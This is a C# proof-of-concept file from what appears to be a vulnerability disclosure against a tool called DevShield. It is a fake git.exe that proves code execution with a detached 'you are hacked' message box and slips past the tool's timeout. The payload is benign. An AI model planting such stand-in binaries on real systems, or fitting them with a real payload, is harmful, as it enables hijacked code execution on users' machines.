// Stand-in for git.exe used by the DevShield finding-2 proof-of-concept.
// It ignores the git arguments DevShield passes, proves it ran, and exits fast.
//
// Why it exits fast: DevShield kills the git call after a few seconds (its
// timeout). If the message box were shown by THIS process, that kill would
// close it. Instead this process:
//   1. prints "hello" to stdout (the reliable marker in CLI / headless runs),
//   2. launches a SEPARATE, detached copy of itself to show the message box, and
//   3. returns 0 immediately, so DevShield is satisfied and never kills anything.
// The detached copy outlives us, so the box stays open until the user clicks OK.
//
// It does nothing else: no files touched, no network, no persistence.
// A real attacker would run arbitrary code here instead.
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

class Program
{
    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    static extern int MessageBox(IntPtr hWnd, string text, string caption, uint type);

    const string PopupFlag = "--poc-popup";

    static int Main(string[] args)
    {
        if (args.Length == 1 && args[0] == PopupFlag)
        {
            // MB_OK (0x0): only an OK button, so it waits for the click.
            // MB_ICONINFORMATION (0x40) + MB_SYSTEMMODAL (0x1000): on top, stays put.
            MessageBox(IntPtr.Zero, "hello - you are hacked", "DevShield PoC (finding 2)", 0x40 | 0x1000);
            return 0;
        }

        Console.WriteLine("hello");
        try
        {
            string self = Process.GetCurrentProcess().MainModule.FileName;
            Process.Start(new ProcessStartInfo
            {
                FileName = self,
                Arguments = PopupFlag,
                UseShellExecute = true,   // detach from our console / parent
                CreateNoWindow = true
            });
        }
        catch { /* best effort; stdout "hello" already proves execution */ }

        return 0;   // exit now so the popup outlives this process
    }
}
